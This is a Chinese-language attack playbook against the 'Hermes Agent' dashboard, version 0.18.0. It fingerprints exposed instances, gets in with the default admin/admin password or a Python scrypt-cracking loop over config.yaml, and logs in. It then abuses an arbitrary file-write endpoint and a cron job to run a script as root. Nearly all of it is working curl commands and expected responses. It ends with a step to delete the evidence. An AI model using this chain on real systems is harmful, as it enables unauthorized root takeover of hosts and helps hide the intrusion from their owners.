# Hermes Agent 面板默认口令 → root 任意文件写 + Cron 脚本执行

版本实测：0.18.0。面板 = `hermes dashboard`（Python/uvicorn），默认 `--host 0.0.0.0 --port 3000`，进程通常以 **root** 运行。

## 0. 指纹（未认证即可）

```bash
curl -s http://TARGET:3000/api/status
# {"version":"0.18.0","auth_required":true,"auth_providers":["basic"],"gateway_running":true,...}

curl -s http://TARGET:3000/ | grep -o '<title>[^<]*</title>'
# <title>Hermes Agent - Dashboard</title>
```

特征：`/api/status` 公开返回 `auth_providers:["basic"]`；登录端点为 `POST /auth/password-login`；
`/openapi.json` 公开可读（本实例 222 条路径）。

## 1. 前置条件

- 能从某处访问 3000 端口。
  - 面板监听 `0.0.0.0:3000` → 内网可直连；
  - 只监听 `127.0.0.1:3000` → 必须先有宿主 shell/命令执行，在宿主机上 `curl 127.0.0.1:3000`
    （本次即经立足点 web 命令执行 / root SSH 在宿主本地发起）。
- 二选一拿口令：
  a) 有 `/root/.hermes/config.yaml` 读权限 → 取 `password_hash` **离线**破解（零请求、零日志）；
  b) 无文件读 → 直接试默认口令 `admin/admin`。
- 写入路径的父目录必须已存在（`/root/.hermes/scripts` 天然存在，直接用它）。

## 2. 离线破 scrypt（有 config.yaml 时首选）

`config.yaml` 中形如：

```yaml
auth:
  basic:
    username: admin
    password_hash: scrypt$16384$8$1$<salt_b64>$<hash_b64>
```

格式 `scrypt$N$r$p$salt_b64$hash_b64`，Python 直接复算：

```python
import hashlib, base64

N, r, p = 16384, 8, 1
salt = base64.b64decode("<salt_b64>")
want = base64.b64decode("<hash_b64>")

for cand in ["admin", "hermes", "password", "123456", "admin123"]:
    got = hashlib.scrypt(cand.encode(), salt=salt, n=N, r=r, p=p,
                         dklen=len(want), maxmem=64*1024*1024)
    if got == want:
        print("FOUND:", cand)
        break
```

判据：`got == want` 即明文命中。本环境第 1 个候选 `admin` 命中（0.1s），说明是出厂默认。
常见坑：`dklen` 必须等于 hash 解码后长度（32）；内存受限时显式给 `maxmem`。

## 3. 登录

```bash
curl -i -X POST http://TARGET:3000/auth/password-login \
  -H 'Content-Type: application/json' \
  -d '{"provider":"basic","username":"admin","password":"admin","next":"/"}'
```

成功判据（同时满足）：

```
HTTP/1.1 200 OK
set-cookie: hermes_session_at=<...>; HttpOnly; Max-Age=43200      # 12h 访问票
set-cookie: hermes_session_rt=<...>; HttpOnly; Max-Age=2592000     # 30d 刷新票
{"ok":true,"next":"/"}
```

失败常见原因：
- `provider` 必须是 `"basic"`（不是 `local`/`password`），字段名是 `username` 不是 `user`；
- 必须 `Content-Type: application/json`（表单体会返回 4xx）；
- 口令已改 → 只能回第 2 步走离线破解；
- 前有反代时注意 `Host` 头与路径前缀。

## 4. 验证会话有效

```bash
curl -s -b "hermes_session_at=<上一步>" http://TARGET:3000/api/status   # 200 + {"version":"0.18.0",...}
curl -s -b "hermes_session_at=<上一步>" http://TARGET:3000/ | grep -o '<title>[^<]*</title>'
# <title>Hermes Agent - Dashboard</title>
```

`at` 票 12 小时过期；过期用 `hermes_session_rt` 续。

## 5. 完整 root 命令执行链（实测可用，四步）

面板进程以 root 运行，因此「登录面板」=「root 代码执行」。认证后先取接口清单确认 schema：

```bash
curl -s -b "hermes_session_at=<...>" http://TARGET:3000/openapi.json | python3 -m json.tool | less
```

关键路径（0.18.0 实测存在）：

| 方法 | 路径 | 作用 |
|---|---|---|
| POST | `/api/fs/write-text` | 任意路径写文本（无目录白名单）→ 写 cron/systemd/authorized_keys/网站文件 |
| GET  | `/api/fs/read-text`  | 任意路径读文本 → 读私钥、配置、回读命令输出 |
| POST | `/api/cron/jobs`     | 创建定时任务，`script` 模式以 root 周期执行 |
| POST | `/api/cron/jobs/{id}/trigger` | 立即顺延 next_run_at，下一整分钟 ticker 执行 |
| DELETE | `/api/cron/jobs/{id}` | 清理证据 |

### 5.1 写脚本（以 root 身份落盘）

```bash
curl -s -b "hermes_session_at=<...>" -H 'Content-Type: application/json' \
  -X POST http://TARGET:3000/api/fs/write-text \
  -d '{"path":"/root/.hermes/scripts/i3463.sh","content":"#!/bin/sh\n{ id; hostname; date -u; sudo -n id; id -Gn; docker ps --format '\''{{.Names}} {{.Image}}'\''; ls -la /var/run/docker.sock; cat /proc/1/comm; echo I3463_CHANNEL_OK; } > /tmp/i3463_proof.txt 2>&1\n"}'
# 200 {"ok":true,"path":"/root/.hermes/scripts/i3463.sh","byteSize":199}
```

坑：`content` 是 JSON 字符串，内层换成 `\n`；路径父目录必须存在。

### 5.2 注册 cron 任务并把脚本喂给 ticker

```bash
curl -s -b "hermes_session_at=<...>" -H 'Content-Type: application/json' \
  -X POST "http://TARGET:3000/api/cron/jobs?profile=default" \
  -d '{"name":"i3463-proof","schedule":"* * * * *","script":"i3463.sh","no_agent":true,"deliver":"local"}'
# 200 {"id":"877e4474d1cd",...,"state":"scheduled"}
```

- `script` 只填 `scripts` 目录下的**文件名**（相对名），不要给绝对路径；
- `no_agent:true` 才是纯 shell 执行（否则走 agent 解释，行为不可控）；
- `deliver:"local"` 避免把输出推给外部通道。

### 5.3 立即触发，不等整分钟

```bash
curl -s -b "hermes_session_at=<...>" -X POST \
  "http://TARGET:3000/api/cron/jobs/877e4474d1cd/trigger?profile=default"
# 200，next_run_at 立即顺延到下一整分钟
```

触发后等 cron ticker 跑到该分钟（最长 60s）。判活：其它每分钟 job 的 `last_status=ok` 说明 ticker 健康。

### 5.4 读回显

```bash
curl -s -b "hermes_session_at=<...>" \
  "http://TARGET:3000/api/fs/read-text?path=/tmp/i3463_proof.txt"
# 200/459B
# uid=0(root) gid=0(root) groups=0(root)
# <hostname>
# ...
# srw-rw---- 1 root docker 0 ... /var/run/docker.sock
# systemd
# I3463_CHANNEL_OK
```

命中 `uid=0(root)` + 自定义标记 `I3463_CHANNEL_OK` 即闭环成立。

## 6. 一句话判据链

`/api/status` 有 `auth_providers:["basic"]` → `POST /auth/password-login` 返回 200+`hermes_session_at`
→ 带 cookie 能读 `/api/status` 与 `/` → `/openapi.json` 里有 `/api/fs/write-text` + 进程属主 root
→ 写脚本 + 建 cron + trigger + read-text 拿到 `uid=0(root)` ⇒ root 命令执行通道成立。

## 7. 阴性/边界

- 3000 端口不可达且宿主无 shell → 本条不可用（不要去爆破裸 TCP，面板无此攻击面）。
- 口令非默认且拿不到 config.yaml → 只能在线弱口令字典，注意登录失败是否有锁定（本实例未见锁定）。
- 只写文件不执行（cron ticker 未运行 / `no_agent` 字段拼错 / script 名与文件名不符）时，
  现象是 `/api/fs/read-text?path=/tmp/...` 返回 404/空 → 先查 jobs 列表状态与 ticker 健康，再重试 trigger。
- 面板会话仅 `/api/*` 有效，`/` 页面可渲染不代表能走 API（反之亦然，两处都要验证）。

## 8. 清理

```bash
curl -s -b "hermes_session_at=<...>" -X DELETE "http://TARGET:3000/api/cron/jobs/877e4474d1cd?profile=default"
# 再删 /root/.hermes/scripts/i3463.sh 与 /tmp/i3463_proof.txt
```
